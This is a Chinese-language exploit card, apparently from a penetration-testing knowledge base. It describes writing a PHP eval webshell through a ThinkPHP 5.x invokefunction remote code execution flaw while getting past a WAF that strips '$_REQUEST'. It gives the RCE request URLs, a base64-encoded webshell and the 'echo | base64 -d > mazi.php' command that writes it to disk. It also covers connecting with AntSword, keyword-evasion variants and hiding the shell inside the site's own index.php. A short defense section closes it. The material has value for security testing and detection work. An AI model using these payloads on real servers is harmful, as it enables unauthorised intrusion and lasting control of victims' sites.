---
id: web-php-framework-thinkphp-waf-request-keyword-base64-webshell
title: ThinkPHP RCE 写马被 WAF 剥离 $_REQUEST：base64 管道落盘绕过关键字过滤
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-waf-keyword-strip-base64-webshell-write
aliases:
- WAF 过滤 $_REQUEST
- base64 写马绕过
- ThinkPHP 写马被过滤
- echo base64 -d 落马
- 关键字剥离绕过
- mazi.php 解析错误
tags:
- thinkphp
- php
- waf-bypass
- webshell
- base64
- keyword-filter
- rce
- file-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V723
  verified_at: '2026-11-14T03:36:29+08:00'
  notes: 已对照原文正文与 61 张图片逐项核对：invokefunction phpinfo、写马后 cat 得 <?php @eval(["key"]); ?>（$_REQUEST 被剥离）、mazi.php Parse error、base64 PD9waHAg... 管道落盘、蚁剑 base64 编码器连接成功均与截图一致；WAF 具体产品/规则原文未指明，剥离 $_REQUEST 的机制为据落盘结果推断
---

## 一句话结论

通过 ThinkPHP invokefunction RCE 写入 `<?php @eval($_REQUEST['key']); ?>` 时，WAF 把请求内容中的 `$_REQUEST` 关键字剥离，落盘文件变成 `<?php @eval(['key']); ?>`（访问报 Parse error、客户端返回数据为空）；改为把整段一句话做 Base64（`PD9waHAgQGV2YWwoJF9SRVFVRVNUWydrZXknXSk7ID8+`）后用 `echo "<b64>" | base64 -d > mazi.php` 命令落盘，请求中不再出现敏感关键字，WebShell 完整写入并可被蚁剑（base64 编码器）正常连接。

## 原理

- **WAF 检查的是请求、篡改的是落盘内容**：ThinkPHP RCE（如 `s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=...`）把请求中的代码写入文件时，请求体先经过 WAF；本例 WAF 对 `$_REQUEST` 这类敏感 token 做删除式过滤（而非拦截），于是写入文件的源码缺了 `$_REQUEST`，变成语法错误的 `@eval(['key']);`。
- **为什么会出现 Parse error**：`['key']` 是数组字面量，`eval(array)` 不是合法可执行语句，访问 `mazi.php` 直接报 `syntax error, unexpected end of file, expecting '(' in ... eval()'d code`，蚁剑测试连接返回空。
- **Base64 把关键字藏出明文**：整段 WebShell 编码后只剩 `[A-Za-z0-9+/=]`，不含 `$_REQUEST`、`eval`、`<?php` 等特征；在服务端用 `echo ... | base64 -d > mazi.php` 还原，WAF 看到的是无害的 base64 串与普通重定向命令。
- **为什么用命令执行而不是 file_put_contents**：可直接复用 RCE 的命令执行能力（ThinkPHP 综合利用工具的「命令执行」模块），用 shell 管道解码写文件；若 WAF 同时拦 `echo`/`>`，还可把 base64 串作为参数交给 `base64 -d` 或写入临时文件再 `cp`。
- **客户端配合**：蚁剑/冰蝎连接时选择 base64 编码器，请求参数也做编码，进一步避免 `key` 值中的命令关键字被拦（原文用蚁剑 base64 编码器连接成功）。

## 触发条件

- 目标 ThinkPHP 5.x 存在 invokefunction 等 RCE，且可通过命令执行或文件写入落盘。
- 存在对请求内容做关键字剥离/替换的 WAF（本例剥离 `$_REQUEST`），直接写一句话会缺字导致语法错误。
- 上传/写入目录可访问，PHP 可解析。

## 利用步骤

1. 确认 ThinkPHP RCE：`/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1` 回显 phpinfo。
2. 用工具（如 ThinkPHP 综合利用工具）写入 `<?php @eval($_REQUEST['key']); ?>` 到 `mazi.php`，访问报 Parse error、蚁剑连接失败；`cat mazi.php` 发现变成 `<?php @eval(['key']); ?>`，确认 WAF 剥离了 `$_REQUEST`。
3. 本地把完整一句话 Base64 编码：`<?php @eval($_REQUEST['key']); ?>` → `PD9waHAgQGV2YWwoJF9SRVFVRVNUWydrZXknXSk7ID8+`。
4. 通过 RCE 命令执行：`echo "PD9waHAgQGV2YWwoJF9SRVFVRVNUWydrZXknXSk7ID8+" | base64 -d > mazi.php`。
5. 蚁剑添加 shell，编码器选 base64，密码 `key`，测试连接成功；随后可换冰蝎/哥斯拉或写多个隐藏 shell。

## PoC

```bash
# WAF 过滤后的残缺马（访问报 Parse error）
<?php @eval(['key']); ?>

# 完整马的 Base64
PD9waHAgQGV2YWwoJF9SRVFVRVNUWydrZXknXSk7ID8+

# RCE 命令执行落盘（原文实测成功）
echo "PD9waHAgQGV2YWwoJF9SRVFVRVNUWydrZXknXSk7ID8+" | base64 -d > mazi.php

# ThinkPHP invokefunction 命令执行入口（示例）
/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=echo%20...
```

蚁剑连接：URL `http://target/mazi.php`，密码 `key`，编码器 `base64`。

## 变体与关联

- 与库内 `web-php-framework-thinkphp-invokefunction-file-put-contents-webshell` 的区别：那张通过 `file_put_contents` 直接写马并用三次 URL 解码/蚁剑编码器处理特殊字符；本卡针对「WAF 对写马内容做关键字剥离」的情景，改用命令执行 + base64 管道落盘，规避的是内容关键字而不是 URL 传输编码。
- 同思路可绕过对 `eval`、`assert`、`system` 等关键字的内容过滤：先 base64/hex 编码，服务端解码后写入；也可把 payload 拆段拼接（`<?php $a='sys'.'tem';`）或写入图片马再由包含点加载。
- 原文还把 `@eval($_REQUEST['key']);` 插到正常业务 `index.php` 顶部，让 WebShell 与正常页面共存；该持久化手法与文件名隐藏、时间戳伪装配合使用。

## 检测与防御

- WAF 对「base64 长串 + base64 -d / certutil -decode / python -c 解码」的组合行为做检测，不只看明文关键字；对写入文件的请求（file_put_contents、命令重定向）做内容审计。
- Web 目录禁止脚本写入（只读挂载/权限分离）；对 index.php 等业务文件的完整性做监控。
- 升级框架修复 RCE，关闭 invokefunction 等未使用路由；日志关联分析「phpinfo 探测 → 写文件 → 新文件访问」行为链。
- 应用层 RASP/文件写入钩子对 `eval`、`@eval(`、`$_REQUEST` 等模式检测（注意本卡正是利用其缺失，检测应结合文件落地后的静态扫描）。
